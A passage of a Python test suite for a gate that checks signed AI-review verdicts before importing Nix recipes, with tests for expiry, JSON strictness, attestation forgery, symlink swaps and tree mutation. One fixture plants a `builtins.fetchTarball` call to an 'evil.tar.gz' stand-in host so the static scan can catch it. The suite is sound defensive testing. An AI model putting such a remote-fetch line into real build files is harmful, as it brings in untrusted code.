    assert decision.reviewer_family is None


# ---------------------------------------------------------------------------
# Freshness / timestamp checks
# ---------------------------------------------------------------------------


def test_expired_verdict_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    # Expired 1 second before now_utc and also exact boundary now_utc == expires_utc.
    for exp in ("2026-12-18T11:59:59Z", NOW_UTC):
        doc = _make_valid_verdict(tree_sha, issued_utc="2026-12-18T10:00:00Z", expires_utc=exp)
        decision = evaluate_db_import_gate(
            recipe,
            policy=_make_policy(),
            now_utc=NOW_UTC,
            verdict_data=doc,
            author_model="anthropic/claude-opus-4-6",
        )
        assert decision.verdict == "refuse"
        assert decision.reason_code == "db_verdict_expired"


def test_future_skewed_verdict_refused_and_within_skew_allowed(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)

    # 301 seconds in the future exceeds default 300s skew -> refused.
    skewed_doc = _make_valid_verdict(
        tree_sha, issued_utc="2026-12-18T12:05:01Z", expires_utc="2026-12-18T18:00:00Z"
    )
    refused = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=skewed_doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert refused.verdict == "refuse"
    assert refused.reason_code == "db_verdict_future_skewed"

    # Exactly 300 seconds in the future -> allowed.
    edge_doc = _make_valid_verdict(
        tree_sha, issued_utc="2026-12-18T12:05:00Z", expires_utc="2026-12-18T18:00:00Z"
    )
    allowed = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=edge_doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert allowed.verdict == "allow"


@pytest.mark.parametrize(
    "ts_mutator",
    [
        lambda d: d.pop("issued_utc"),
        lambda d: d.pop("expires_utc"),
        lambda d: d.update({"issued_utc": "2026-02-30T00:00:00Z"}),
        lambda d: d.update({"expires_utc": "2026-12-18T12:00:00+00:00"}),
        lambda d: d.update({"issued_utc": EXPIRES_UTC, "expires_utc": ISSUED_UTC}),
        lambda d: d.update({"issued_utc": ISSUED_UTC, "expires_utc": "2027-06-01T00:00:00Z"}),
    ],
)
def test_missing_malformed_inverted_or_over_ttl_timestamps_refused(
    tmp_path: Path, ts_mutator: Any
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, sign=False)
    ts_mutator(doc)
    doc = _sign_verdict_doc(doc)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_verdict_timestamp_invalid"


def test_naive_datetime_now_utc_refused() -> None:
    naive = datetime.datetime(2026, 12, 18, 12, 0, 0)
    with pytest.raises(DbImportGateError) as err:
        verify_verdict_freshness(ISSUED_UTC, EXPIRES_UTC, now_utc=naive)
    assert err.value.reason_code == "db_verdict_timestamp_invalid"


def test_year_9999_freshness_check_avoids_datetime_overflow(tmp_path: Path) -> None:
    # Adding 300s skew to 9999-12-31T23:58:00Z would overflow datetime.max; timedelta diff must not.
    verify_verdict_freshness(
        "9999-12-31T23:57:00Z",
        "9999-12-31T23:59:59Z",
        now_utc="9999-12-31T23:58:00Z",
    )
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(
        tree_sha,
        issued_utc="9999-12-31T23:57:00Z",
        expires_utc="9999-12-31T23:59:59Z",
    )
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc="9999-12-31T23:58:00Z",
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "allow"


# ---------------------------------------------------------------------------
# Strict JSON parsing, schema validation, live static scan, and frontend bans
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "raw_json",
    [
        b'{"schema_version": 1, "schema_version": 1}',
        b'{"ai_review": {"human_ack": true, "human_ack": false}}',
        b'{"schema_version": NaN}',
        b'{"schema_version": Infinity}',
        b'{"schema_version": -Infinity}',
        b'["not", "an", "object"]',
        b"",
        b"\xff\xfe{}",
    ],
)
def test_strict_json_parser_rejects_duplicate_keys_nan_infinity_and_malformed(
    tmp_path: Path, raw_json: bytes
) -> None:
    with pytest.raises(DbImportGateError) as err:
        parse_strict_verdict_json(raw_json)
    assert err.value.reason_code == "db_verdict_json_malformed"

    recipe = _make_recipe_dir(tmp_path)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_bytes=raw_json,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_verdict_json_malformed"


def test_unknown_fields_in_verdict_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, overrides={"unexpected_field": "sneaky"})
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_verdict_schema_invalid"


def test_symlinked_verdict_json_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    real_v = _write_verdict(tmp_path, _make_valid_verdict(tree_sha), "real.json")
    link_v = tmp_path / "link.json"
    link_v.symlink_to(real_v)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_path=link_v,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_verdict_file_invalid"


@pytest.mark.parametrize("bad_frontend", ["guile", "guix", "python"])
def test_unsupported_frontends_refused(tmp_path: Path, bad_frontend: str) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, overrides={"frontend": bad_frontend})
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_frontend_unsupported"


def test_live_static_scan_catches_unsafe_nix_even_with_forged_passing_verdict(
    tmp_path: Path,
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    (recipe / "lib" / "common.nix").write_text(
        'builtins.fetchTarball { url = "https://example.invalid/evil.tar.gz"; }\n',
        encoding="utf-8",
    )
    tree_sha = _independent_tree_sha256(recipe)
    # Even a validly signed verdict claiming static_scan passed cannot bypass the live scan.
    forged_doc = _make_valid_verdict(tree_sha)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=forged_doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_static_scan_failed"
    assert decision.static_scan_passed is False
    assert decision.findings_count >= 1


def test_verdict_with_rejecting_ai_review_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, sign=False)
    doc["ai_review"]["status"] = "reject"
    doc = _sign_verdict_doc(doc)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_verdict_rejected"


# ---------------------------------------------------------------------------
# L6 opaque diagnostics & zero-leak boundary
# ---------------------------------------------------------------------------


def test_l6_diagnostics_never_leak_paths_or_sentinel_bytes(tmp_path: Path) -> None:
    secret_dir = tmp_path / f"private-{SENTINEL}"
    secret_dir.mkdir()
    (secret_dir / "site.nix").write_text("{ services = {}; }\n", encoding="utf-8")
    tree_sha = _independent_tree_sha256(secret_dir)

    verdict_doc = _make_valid_verdict(tree_sha, summary=f"contains {SENTINEL} in summary")
    verdict_path = _write_verdict(tmp_path, verdict_doc, f"verdict-{SENTINEL}.json")

    def failing_eval(_snap: RecipeSnapshot) -> bool:
        raise RuntimeError(f"boom path={secret_dir} secret={SENTINEL}")

    decision = evaluate_db_import_gate(
        secret_dir,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_path=verdict_path,
        author_model="anthropic/claude-opus-4-6",
        evaluator=failing_eval,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_evaluator_failed"
    rendered = json.dumps(decision.to_dict(), sort_keys=True)
    assert SENTINEL not in rendered
    assert str(secret_dir) not in rendered
    assert str(verdict_path) not in rendered
    assert decision.reason_code in REASON_CODES
    assert len(decision.diagnostic) <= 256


def test_db_gate_decision_post_init_invariants() -> None:
    with pytest.raises(ValueError, match="reason_code"):
        DbGateDecision(
            verdict="refuse",
            reason_code="allow",
            tree_sha256=None,
            reviewer_family=None,
            snapshot_files_count=0,
            diagnostic="bad",
        )
    with pytest.raises(ValueError, match="strict_release"):
        DbGateDecision(
            verdict="allow",
            reason_code="allow",
            tree_sha256="sha256:" + "a" * 64,
            reviewer_family="openai",
            snapshot_files_count=1,
            diagnostic=db_import_gate._L6_DIAGNOSTICS["allow"],
            strict_release=False,
            attestation_verified=True,
            static_scan_passed=True,
            post_check_verified=True,
        )
    with pytest.raises(ValueError, match="attestation_verified"):
        DbGateDecision(
            verdict="allow",
            reason_code="allow",
            tree_sha256="sha256:" + "a" * 64,
            reviewer_family="openai",
            snapshot_files_count=1,
            diagnostic=db_import_gate._L6_DIAGNOSTICS["allow"],
            attestation_verified=False,
            static_scan_passed=True,
            post_check_verified=True,
        )
    with pytest.raises(ValueError, match="static_scan_passed"):
        DbGateDecision(
            verdict="allow",
            reason_code="allow",
            tree_sha256="sha256:" + "a" * 64,
            reviewer_family="openai",
            snapshot_files_count=1,
            diagnostic=db_import_gate._L6_DIAGNOSTICS["allow"],
            attestation_verified=True,
            static_scan_passed=False,
            post_check_verified=True,
        )
    with pytest.raises(ValueError, match="post_check_verified"):
        DbGateDecision(
            verdict="allow",
            reason_code="allow",
            tree_sha256="sha256:" + "a" * 64,
            reviewer_family="openai",
            snapshot_files_count=1,
            diagnostic=db_import_gate._L6_DIAGNOSTICS["allow"],
            attestation_verified=True,
            static_scan_passed=True,
            post_check_verified=False,
        )
    assert "openai" in KNOWN_MODEL_FAMILIES


# ---------------------------------------------------------------------------
# Cryptographic CI attestation authentication & forgery resistance (HIGH / P1)
# ---------------------------------------------------------------------------


def test_self_asserted_ci_attested_without_signature_refused(tmp_path: Path) -> None:
    """Self-asserted attestation.mode == 'ci-attested' without Ed25519 signature MUST fail closed."""
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    unsigned_doc = _make_valid_verdict(tree_sha, sign=False)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=unsigned_doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_attestation_unauthenticated"
    assert decision.attestation_verified is False


def test_unenrolled_signer_ed25519_signature_refused(tmp_path: Path) -> None:
    """A valid Ed25519 signature from a key NOT enrolled in policy.trusted_attestation_keys MUST fail."""
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    forged_doc = _make_valid_verdict(tree_sha, signer_seed=SEED_UNENROLLED)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(trusted_attestation_keys=frozenset({KEY_CI_PRIMARY})),
        now_utc=NOW_UTC,
        verdict_data=forged_doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_attestation_unauthenticated"
    assert decision.attestation_verified is False


def test_enrolled_secondary_key_allowed_for_key_rotation(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, signer_seed=SEED_CI_ALT)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(trusted_attestation_keys=frozenset({KEY_CI_PRIMARY, KEY_CI_ALT})),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "allow"
    assert decision.attestation_verified is True


@pytest.mark.parametrize(
    "tamper_fn",
    [
        # Tamper tree digest after signing
        lambda d: d.update({"tree_sha256": "sha256:" + "0" * 64}),
        # Tamper reviewer identity after signing
        lambda d: d["ai_review"].update({"reviewer": "google/gemini-4-neon"}),
        # Tamper AI review status after signing
        lambda d: d["ai_review"].update({"status": "reject"}),
        # Tamper AI review summary after signing
        lambda d: d["ai_review"].update({"summary": "Tampered summary"}),
        # Tamper author_model after signing
        lambda d: d.update({"author_model": "xai/grok-4"}),
        # Extend expires_utc after signing
        lambda d: d.update({"expires_utc": "2026-12-25T00:00:00Z"}),
        # Shift issued_utc after signing
        lambda d: d.update({"issued_utc": "2026-12-18T11:31:00Z"}),
        # Tamper attestation run_id after signing
        lambda d: d["attestation"].update({"run_id": "gha-db-gate-9999"}),
        # Tamper attestation issuer after signing
        lambda d: d["attestation"].update({"issuer": "evil-runner"}),
        # Add optional namespace after signing
        lambda d: d.update({"namespace": "demo"}),
        # Flip one nibble in the Ed25519 signature
        lambda d: d["attestation"].update(
            {
                "signature": d["attestation"]["signature"][:-1]
                + ("0" if d["attestation"]["signature"][-1] != "0" else "1")
            }
        ),
    ],
)
def test_post_signing_field_or_signature_tamper_refused(
    tmp_path: Path, tamper_fn: Any
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha)
    tamper_fn(doc)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_attestation_unauthenticated"
    assert decision.attestation_verified is False


def test_cross_protocol_raw_jcs_signature_without_domain_separator_refused(tmp_path: Path) -> None:
    """Signature over raw JCS (omitting VERDICT_SIGNING_DOMAIN) MUST be refused."""
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, sign=False)
    doc["attestation"]["attestation_kind"] = VERDICT_ATTESTATION_KIND
    doc["attestation"]["sig_alg"] = "ed25519"
    doc["attestation"]["signer"] = KEY_CI_PRIMARY
    # Sign raw JCS without domain prefix `tendcf-db-import-verdict-v1\x00`.
    raw_jcs = rfc8785.dumps(doc)
    doc["attestation"]["signature"] = "ed25519-sig:" + _SIGNER.sign(SEED_CI_PRIMARY, raw_jcs).hex()

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_attestation_unauthenticated"


@pytest.mark.parametrize(
    "bad_att_patch",
    [
        {"attestation_kind": "ai-review-attestation"},
        {"sig_alg": "none"},
        {"sig_alg": "hs256"},
        {"signer": "ed25519:" + "00" * 32},  # small-order torsion point
        {"signature": "ed25519-sig:" + "ff" * 64},  # non-canonical / S >= L
    ],
)
def test_bad_attestation_kind_alg_or_malleable_ed25519_refused(
    tmp_path: Path, bad_att_patch: dict[str, Any]
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha)
    doc["attestation"].update(bad_att_patch)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_attestation_unauthenticated"


def test_expected_run_id_and_allowed_attestation_issuers_enforced(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, issuer="github-actions", run_id="gha-run-42")

    # Matching run_id and issuer -> allow.
    ok = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(allowed_attestation_issuers=frozenset({"github-actions"})),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
        expected_run_id="gha-run-42",
    )
    assert ok.verdict == "allow"

    # Mismatched expected_run_id -> refused.
    bad_run = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
        expected_run_id="gha-run-99",
    )
    assert bad_run.verdict == "refuse"
    assert bad_run.reason_code == "db_attestation_unauthenticated"

    # Disallowed issuer -> refused.
    bad_issuer = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(allowed_attestation_issuers=frozenset({"ci-job-b-prime"})),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert bad_issuer.verdict == "refuse"
    assert bad_issuer.reason_code == "db_attestation_unauthenticated"


def test_verify_verdict_attestation_direct_helper(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha)
    signer = verify_verdict_attestation(doc, trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}))
    assert signer == KEY_CI_PRIMARY

    with pytest.raises(DbImportGateError) as err_empty:
        verify_verdict_attestation(doc, trusted_attestation_keys=frozenset())
    assert err_empty.value.reason_code == "db_ci_policy_invalid"


# ---------------------------------------------------------------------------
# Strict-release hardening regressions (cross-family, live scan, lockfile,
# post-check modes/git-tree, long-path sealing, symlink-safe/observable cleanup,
# and setup fd leak protection)
# ---------------------------------------------------------------------------


def test_run_static_scan_false_refused_in_strict_release(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        run_static_scan=False,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_ci_policy_invalid"


def test_verdict_namespace_rejected_when_lock_entry_has_no_namespace(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    git_sha1 = _independent_git_tree_hash(recipe, alg="sha1")

    locked_no_ns = LockedInput(
        name="demo-recipe",
        type="git",
        url="https://example.invalid/frdminc/demo-recipe",
        ref="refs/heads/main",
        rev="a" * 40,
        tree=git_sha1,
        namespace=None,
    )

    # Verdict naming a namespace when lock entry has None -> refused!
    ns_verdict = _make_valid_verdict(
        tree_sha,
        overrides={"input_name": "demo-recipe", "namespace": "demo"},
    )
    refused = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=ns_verdict,
        author_model="anthropic/claude-opus-4-6",
        locked_input=locked_no_ns,
    )
    assert refused.verdict == "refuse"
    assert refused.reason_code == "db_lockfile_pin_mismatch"

    # Verdict omitting namespace when lock entry has None -> still allowed!
    no_ns_verdict = _make_valid_verdict(tree_sha, overrides={"input_name": "demo-recipe"})
    allowed = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=no_ns_verdict,
        author_model="anthropic/claude-opus-4-6",
        locked_input=locked_no_ns,
    )
    assert allowed.verdict == "allow"


def test_midflight_source_exec_bit_change_refused_at_post_check(tmp_path: Path) -> None:
    """Flipping a source file's executable bit mid-flight changes the Git tree pin and MUST refuse."""
    recipe = _make_recipe_dir(tmp_path)
    os.chmod(recipe / "site.nix", 0o644)
    tree_sha = _independent_tree_sha256(recipe)
    git_sha1 = _independent_git_tree_hash(recipe, alg="sha1")
    locked = LockedInput(
        name="demo-recipe",
        type="git",
        url="https://example.invalid/frdminc/demo-recipe",
        ref="refs/heads/main",
        rev="a" * 40,
        tree=git_sha1,
        namespace="demo",
    )

    def flip_exec_bit(_snap: RecipeSnapshot) -> bool:
        os.chmod(recipe / "site.nix", 0o755)
        return True

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        locked_input=locked,
        evaluator=flip_exec_bit,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_midflight_tree_mutation"
    assert decision.post_check_verified is False


@pytest.mark.parametrize("target_kind", ["root", "subdir", "file"])
def test_midflight_snapshot_permission_relaxation_without_byte_change_refused(
    tmp_path: Path, target_kind: str
) -> None:
    """Making a snapshot dir or file writable mid-flight MUST fail verify_snapshot() even with unchanged bytes."""
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)

    def relax_mode(snap: RecipeSnapshot) -> bool:
        if target_kind == "root":
            os.chmod(snap.root, 0o700)
        elif target_kind == "subdir":
            os.chmod(snap.root / "lib", 0o700)
        else:
            os.chmod(snap.root / "site.nix", 0o600)
        return True

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        evaluator=relax_mode,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_midflight_tree_mutation"
    assert decision.post_check_verified is False


def test_deep_nested_long_path_sealing_and_cleanup_succeed(tmp_path: Path) -> None:
    """18 nested 240-byte directories (> 4096-byte relative path) seal and clean up via open fds without ENAMETOOLONG."""
    recipe = tmp_path / "deep-recipe"
    recipe.mkdir()
    comp = "d" * 240
    # Build nested dirs via dir_fd so test setup itself never exceeds PATH_MAX.
    cur_fd = os.open(os.fspath(recipe), os.O_RDONLY | os.O_DIRECTORY)
    try:
        for _ in range(18):
            os.mkdir(comp, 0o700, dir_fd=cur_fd)
            next_fd = os.open(comp, os.O_RDONLY | os.O_DIRECTORY, dir_fd=cur_fd)
            os.close(cur_fd)
            cur_fd = next_fd
        file_fd = os.open(
            "leaf.nix", os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600, dir_fd=cur_fd
        )
        try:
            os.write(file_fd, b"{ services = {}; }\n")
        finally:
            os.close(file_fd)
    finally:
        os.close(cur_fd)

    try:
        tree_sha = compute_recipe_tree_sha256(recipe)
        decision = evaluate_db_import_gate(
            recipe,
            policy=_make_policy(),
            now_utc=NOW_UTC,
            verdict_data=_make_valid_verdict(tree_sha),
            author_model="anthropic/claude-opus-4-6",
        )
        assert decision.verdict == "allow"
        assert decision.snapshot_files_count == 1
    finally:
        db_import_gate._cleanup_snapshot_dir(recipe, strict=True)
        assert not recipe.exists()


@pytest.mark.parametrize("swap_kind", ["subdir", "snap_root"])
def test_cleanup_does_not_follow_symlinks_replacing_snapshot_dirs(
    tmp_path: Path, swap_kind: str
) -> None:
    """CWE-59 regression: cleanup MUST NOT chmod or delete an external target when snapshot dir is replaced by a symlink."""
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)

    victim = tmp_path / "external-victim"
    victim.mkdir()
    victim_file = victim / "keep.txt"
    victim_file.write_text("untouched", encoding="utf-8")
    os.chmod(victim, 0o555)

    snap_parent_holder: list[Path] = []
    try:
        def replace_with_symlink(snap: RecipeSnapshot) -> bool:
            snap_parent_holder.append(snap._parent_tmp)
            if swap_kind == "subdir":
                os.chmod(snap.root, 0o700)
                os.chmod(snap.root / "lib", 0o700)
                (snap.root / "lib" / "common.nix").unlink()
                (snap.root / "lib").rmdir()
                (snap.root / "lib").symlink_to(victim, target_is_directory=True)
            else:
                # Replace snap.root itself inside _parent_tmp with a symlink to victim.
                db_import_gate._cleanup_snapshot_dir(snap.root, strict=True)
                snap.root.symlink_to(victim, target_is_directory=True)
            return True

        decision = evaluate_db_import_gate(
            recipe,
            policy=_make_policy(),
            now_utc=NOW_UTC,
            verdict_data=_make_valid_verdict(tree_sha),
            author_model="anthropic/claude-opus-4-6",
            evaluator=replace_with_symlink,
        )
        assert decision.verdict == "refuse"
        assert decision.reason_code == "db_midflight_tree_mutation"
        # External victim permissions and contents MUST be completely untouched.
        assert stat.S_IMODE(victim.stat().st_mode) == 0o555
        assert victim_file.exists()
        assert victim_file.read_text(encoding="utf-8") == "untouched"
        # Staging parent directory was still cleaned up safely.
        assert snap_parent_holder and not snap_parent_holder[0].exists()
    finally:
        os.chmod(victim, 0o700)


def test_observable_cleanup_failure_on_allow_vs_refusal_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)

    real_rmdir = os.rmdir
    failed_parents: list[Path] = []

    def failing_rmdir(path: Any, *, dir_fd: int | None = None) -> None:
        if dir_fd is None and "tendcf-db-snap-" in os.fspath(path):
            failed_parents.append(Path(os.fspath(path)))
            raise PermissionError(errno.EACCES, "simulated rmdir failure")
        if dir_fd is None:
            real_rmdir(path)
        else:
            real_rmdir(path, dir_fd=dir_fd)

    try:
        monkeypatch.setattr(os, "rmdir", failing_rmdir)

        # On the allow path, incomplete removal MUST surface as db_snapshot_io_error (not allow).
        allow_fail = evaluate_db_import_gate(
            recipe,
            policy=_make_policy(),
            now_utc=NOW_UTC,
            verdict_data=_make_valid_verdict(tree_sha),
            author_model="anthropic/claude-opus-4-6",
        )
        assert allow_fail.verdict == "refuse"
        assert allow_fail.reason_code == "db_snapshot_io_error"

        # On a refusal path, the ORIGINAL refusal reason MUST be preserved even if cleanup fails.
        refuse_preserve = evaluate_db_import_gate(
            recipe,
            policy=_make_policy(),
            now_utc=NOW_UTC,
            verdict_data=_make_valid_verdict(tree_sha),
            author_model="anthropic/claude-opus-4-6",
            evaluator=lambda _snap: False,
        )
        assert refuse_preserve.verdict == "refuse"
        assert refuse_preserve.reason_code == "db_evaluator_failed"
    finally:
        monkeypatch.setattr(os, "rmdir", real_rmdir)
        for leftover in failed_parents:
            if leftover.exists():
                db_import_gate._cleanup_snapshot_dir(leftover, strict=False)


def test_snapshot_setup_failure_closes_src_fd_and_removes_partial_parent(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    recipe = _make_recipe_dir(tmp_path)

    # Case 1: mkdtemp fails -> src_fd must be closed immediately (no FD leak).
    opened_fds: list[int] = []
    real_open_root = db_import_gate._open_recipe_root_fd

    def track_open_root(p: Path) -> int:
        fd = real_open_root(p)
        opened_fds.append(fd)
        return fd

    monkeypatch.setattr(db_import_gate, "_open_recipe_root_fd", track_open_root)
    monkeypatch.setattr(
        db_import_gate.tempfile,
        "mkdtemp",
        lambda **_kw: (_ for _ in ()).throw(OSError(errno.ENOENT, "missing temp parent")),
    )
    with pytest.raises(DbImportGateError) as err1:
        snapshot_recipe_dir(recipe)
    assert err1.value.reason_code == "db_snapshot_io_error"
    assert len(opened_fds) == 1
    with pytest.raises(OSError) as fd_err:
        os.fstat(opened_fds[0])
    assert fd_err.value.errno == errno.EBADF

    # Case 2: setup fails after mkdtemp succeeds -> both src_fd closed AND parent_tmp removed.
    monkeypatch.undo()
    opened_fds.clear()
    created_parents: list[Path] = []
    real_mkdtemp = db_import_gate.tempfile.mkdtemp

    def track_mkdtemp(**kw: Any) -> str:
        d = real_mkdtemp(**kw)
        created_parents.append(Path(d))
        return d

    monkeypatch.setattr(db_import_gate, "_open_recipe_root_fd", track_open_root)
    monkeypatch.setattr(db_import_gate.tempfile, "mkdtemp", track_mkdtemp)
    monkeypatch.setattr(
        Path,
        "mkdir",
        lambda _self, **_kw: (_ for _ in ()).throw(OSError(errno.EIO, "simulated mkdir fail")),
    )
    with pytest.raises(DbImportGateError) as err2:
        snapshot_recipe_dir(recipe)
    assert err2.value.reason_code == "db_snapshot_io_error"
    assert len(opened_fds) == 1
    with pytest.raises(OSError) as fd_err2:
        os.fstat(opened_fds[0])
    assert fd_err2.value.errno == errno.EBADF
    assert len(created_parents) == 1
    assert not created_parents[0].exists()


# ---------------------------------------------------------------------------
# CLI exit codes (`0` allow, `1` refuse, `2` usage error) & subprocess check
# ---------------------------------------------------------------------------


def test_cli_exit_codes_allow_refuse_and_usage_error(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    verdict_path = _write_verdict(tmp_path, _make_valid_verdict(tree_sha))

    # Exit 0: allow with --trusted-attestation-key
    rc_allow = main(
        [
            "--recipe-dir",
            str(recipe),
            "--verdict-json",
            str(verdict_path),
            "--allowed-reviewer-family",
            "openai",
            "--allowed-reviewer-family",
            "google",
            "--trusted-attestation-key",
            KEY_CI_PRIMARY,
            "--expected-run-id",
            "gha-db-gate-1001",
            "--author-model",
            "anthropic/claude-opus-4-6",
            "--now-utc",
            NOW_UTC,
        ]
    )
    out_allow = json.loads(capsys.readouterr().out)
    assert rc_allow == EXIT_ALLOW
    assert out_allow["verdict"] == "allow"
    assert out_allow["reason_code"] == "allow"
    assert out_allow["attestation_verified"] is True
    assert out_allow["tree_sha256"] == tree_sha
    assert out_allow["reviewer_family"] == "openai"
    assert out_allow["snapshot_files_count"] == 2

    # Exit 0: allow with protected-base --trust-root site-trust-root.json
